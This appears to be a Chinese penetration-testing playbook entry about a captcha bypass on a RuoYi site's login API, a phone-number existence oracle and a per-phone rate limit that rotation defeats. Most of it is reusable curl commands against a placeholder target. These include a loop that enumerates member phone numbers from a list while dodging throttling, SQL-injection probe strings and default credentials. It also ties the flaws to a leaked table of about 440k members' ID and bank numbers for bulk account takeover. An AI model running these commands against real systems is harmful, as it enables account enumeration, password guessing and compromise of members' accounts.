# RuoYi（若依）/prod-api/login：图形验证码完全不校验 + 手机号存在性 oracle（含 register 强校验对照）

## 一、结论一句话

`POST /prod-api/login` **完全不读取** `captchaImage` 的 `code`/`uuid`：不提交、提交错误码、提交无效 uuid 三种情形下，只要口令正确都正常返回 `200` 并签发 HS512 JWT。同站 `POST /prod-api/register` 却对齐强校验（错码「验证码错误」、复用「验证码已过期」、一错即作废）⇒ 属**登录接口漏挂**，不是框架不支持。

同时：已注册号与未注册号返回逐字节可区分的文案 ⇒ 零凭据全量会员手机号枚举 oracle；频控为 **per-phone 约 1 次/分钟**（换号即绕过），使登录侧丧失图形验证码这一层对抗。

## 二、前置条件与指纹

```bash
# 若依前后端分离特征：验证码接口返回 base64 JPEG + uuid
curl -sk --noproxy '*' "https://<TARGET>/prod-api/captchaImage" -w '\n%{http_code} %{size_download}\n'
# 期望 200 {"code":200,"msg":"操作成功","img":"/9j/4AAQ...","uuid":"d56906cb7c88..."}
```

- 零账号 / 零 Cookie / 零 Authorization。
- `curl -sk --noproxy '*'` 直连；走平台 mitm 代理会拿到被改写的响应（第一假阴性来源）。
- DNS 与源站不一致时用 `--resolve` 钉源站；网关前缀 `/prod-api`（nginx 剥离前缀后转发到 Spring Boot），前端 `index.<hash>.js` 里 `baseUrl` 即带该前缀。
- 需一个**自建账号**做正例对照（口令正确的那一发才能证明"缺验证码≠缺校验"）。

## 三、主判据：验证码没有被消费（三组变体，正例必须 200+JWT）

| # | POST /prod-api/login body | 实测响应 |
|---|---|---|
| A | `{"phone":"<自建号>","password":"<正确口令>"}`（无 code、无 uuid） | **200 / 227B** `{"code":200,"msg":"操作成功","data":"eyJhbGciOiJIUzUxMiJ9..."}`（184B HS512 JWT） |
| B | `{...,"code":"0000","uuid":"deadbeefdeadbeefdeadbeefdeadbeef"}`（故意错码+无效 uuid） | **200 / 227B** 同样成功签发 JWT（`data` 段不同 ⇒ 每次新签） |
| C | `{"phone":"<不存在号>","password":"x","uuid":"deadbeef","code":"1234"}` 等四变体 | 与"无 code/uuid"逐字节相同（`69B`「当前账号不存在，请注册！」） |

**判据**：若服务端真校验验证码，B 应返回「验证码错误 / 验证码失效」。实测 B 直接成功登录 ⇒ `code`/`uuid` 校验分支未被执行。

> 关键：A/B 用的是**口令正确的自建账号**，返回的是 200 + 有效 JWT，而不是"落到账号查询分支"。这比"错口令响应同形"更强——它直接证明登录链路可被无验证码驱动。

## 四、对照组：同站 register 是强校验（排除"该应用不支持验证码"）

```bash
UUID=$(curl -sk --noproxy '*' "https://<TARGET>/prod-api/captchaImage" | python3 -c 'import sys,json;print(json.load(sys.stdin)["uuid"])')
curl -sk --noproxy '*' -X POST "https://<TARGET>/prod-api/register" -H 'Content-Type: application/json' \
  -d "{\"phone\":\"<新号>\",\"code\":\"0000\",\"uuid\":\"$UUID\",\"password\":\"Test123456\"}" \
  -w '\n[%{http_code} %{size_download}]\n'
```

| 提交 | 实测 |
|---|---|
| 错 code + 有效 uuid | `200 / 59B {"code":500,"msg":"验证码错误"}` |
| uuid 与 code 不配对 | `{"code":500,"msg":"验证码错误"}` |
| 复用同一 uuid+code | `{"code":500,"msg":"验证码已过期"}` |
| 一错之后第 11 次投正确 code | 仍 `验证码已过期`（一错即作废） |

⇒ 框架/配置具备强校验能力，`/login` 的缺失是**漏挂**，可通过配置修复而非重构。

## 五、手机号存在性 oracle（零凭据）

| 目标状态 | 请求 | 实测响应 |
|---|---|---|
| 已注册 | 正确格式手机号 + 错口令 | `200 / 66B {"code":500,"msg":"登录失败，请输入正确的账号和密码","data":null}` |
| 未注册 | 任意手机号 + 任意口令 | `200 / 47B {"code":500,"msg":"当前账号不存在，请注册！","data":null}` |

两次复投稳定同形；5 个随机未注册号连投 5/5 全部回「当前账号不存在」⇒ 文案/长度稳定可区分，可批量判定手机号是否为本站会员，再对命中号码做定向口令强度验证。

## 六、频控：per-phone 约 1 次/分钟（换号即绕过）

- 5 个**不同**的未注册号连投 5 次：5/5 全部正常（无节流）⇒ 不是 per-IP。
- **同一号**：第 1 次正常，第 2 次起 `39B {"msg":"操作过于频繁","code":500}`；间隔 3s 仍 3/4 被节流；`+65s` / `+75s` / `+85s` 三次全部恢复 ⇒ 单号约 1 次/分钟。
- 结论：对枚举场景几乎无阻力（逐号轮换）；对单账号口令验证有较弱约束，但仍可跨号/跨时段分批进行。

> 口径差异提示：另一轮次在同一站对**不存在的号**连发 8 次错口令未观测到节流。两次观测的号在库状态/时段/落地节点不同，复用时以现场实测为准，不要直接引用"无频控"的绝对结论。

## 七、复现命令（可直接改目标复用）

```bash
T=https://<TARGET>; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 基线：不存在的号（记长度与 md5）
curl -sk --noproxy '*' -A "$UA" -X POST "$T/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"13800000000","password":"Test123456"}' -w '\n[%{http_code} %{size_download}]\n'

# 变体：随机 uuid + 错码（应与基线逐字节相同）
curl -sk --noproxy '*' -A "$UA" -X POST "$T/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"13800000000","password":"x","uuid":"deadbeef","code":"1234"}' -w '\n[%{http_code} %{size_download}]\n'

# 正例：自建账号正确口令，不带任何 code/uuid —— 应直接 200 + JWT
curl -sk --noproxy '*' -A "$UA" -X POST "$T/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"<自建号>","password":"<正确口令>"}' -w '\n[%{http_code} %{size_download}]\n'

# 枚举：每次现取 uuid（形式上的陪跑字段，服务端不看），逐号轮换规避 per-phone 频控
while read p; do
  U=$(curl -sk --noproxy '*' "$T/prod-api/captchaImage" | python3 -c 'import sys,json;print(json.load(sys.stdin)["uuid"])')
  R=$(curl -sk --noproxy '*' -A "$UA" -X POST "$T/prod-api/login" -H 'Content-Type: application/json' \
       -d "{\"phone\":\"$p\",\"password\":\"Zz123456\",\"uuid\":\"$U\",\"code\":\"0000\"}")
  echo "$p -> $R"
  sleep 1.2
done < phones.txt
```

## 八、注入/其它阴性对照（别重复踩）

- `phone` 依次传 `13800138000'`、`13800138000"`、`13800138000') or ('1'='1`、`13800138000' or '1'='1' --` 等 5 组：**全部同一文案、无报错、无布尔分叉** ⇒ 该入口是 MyBatis `#{}` 预编译，不要在这条线上试 query parameter validation。
- `{"username":"admin","password":"admin123"}` → `{"msg":"手机号码不能为空","code":500}` ⇒ 该入口不认 username，RuoYi 默认 `admin/admin123` 口令面在此入口不成立（别浪费时间）。
- 空 body / 缺 phone → 「手机号码不能为空」；表单编码提交 → 「请求参数传递类型错误，请联系管理员」⇒ 请求确实进到了业务层，不是网关或验证码前置拦截。

## 九、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 全部返回 `{"code":401,"msg":"认证失败，无法访问系统资源"}` | 网关前缀或路由不对（有的站是 `/api` 而非 `/prod-api`）；先看前端 bundle 里的 baseUrl |
| 返回「验证码错误 / 验证码失效」 | 该实例确实校验（或接了 aj-captcha）→ 改走 aj-captcha 相关条目 |
| 405 / 404 | 方法或路径错；以 index.js 里的真实 URL 为准 |
| 走平台 mitm 代理 | TLS/响应被改写 → 全阴性假结论；必须 `--noproxy '*'` |
| 找不到「当前账号不存在」文案 | 该站魔改了提示语；改为按 HTTP 状态码 / 响应长度 / body md5 三量分流 |
| 换手机号仍返回同一文案 | 该号确实未注册；用一个已知存在的号做一次阳性基线再判 |
| 第 2 发起 39B「操作过于频繁」 | 命中 per-phone 频控；换号或等 ≥65s |
| 用不存在号测"验证码不校验" | 只能证明"未走到验证码分支"，不能证明"验证码可被绕过直接登录"；必须用自建账号正确口令做正例 |

## 十、边界与影响

- 本条止于「登录侧验证码防护失效 + 枚举 oracle + per-phone 弱频控」，**未对真实会员做口令强度验证**、未取得任何他人账号。
- 危害放大：该站另有 Druid 泄露的 `user_certification`（含 phone/name/id_card/bank_no，约 44 万会员）与全站默认口令 `123456` 面，二者与本条叠加使批量“手机号→会员→口令”链路现实可行。
- 同目标同任务的其它独立缺陷（`/prod-api/common/upload` 零凭据任意文件上传、Druid 默认口令、userAddress 越权）各自独立条目，本条不重复收录。

## 十一、检索词

RuoYi、若依、prod-api、login、captchaImage、uuid、code、验证码未校验、验证码不消费、register 对照、手机号枚举、user enumeration、账号存在性、per-phone 频控、换号绕过、无锁定、弱凭据验证、在线口令验证、zero-cred、HS512、JWT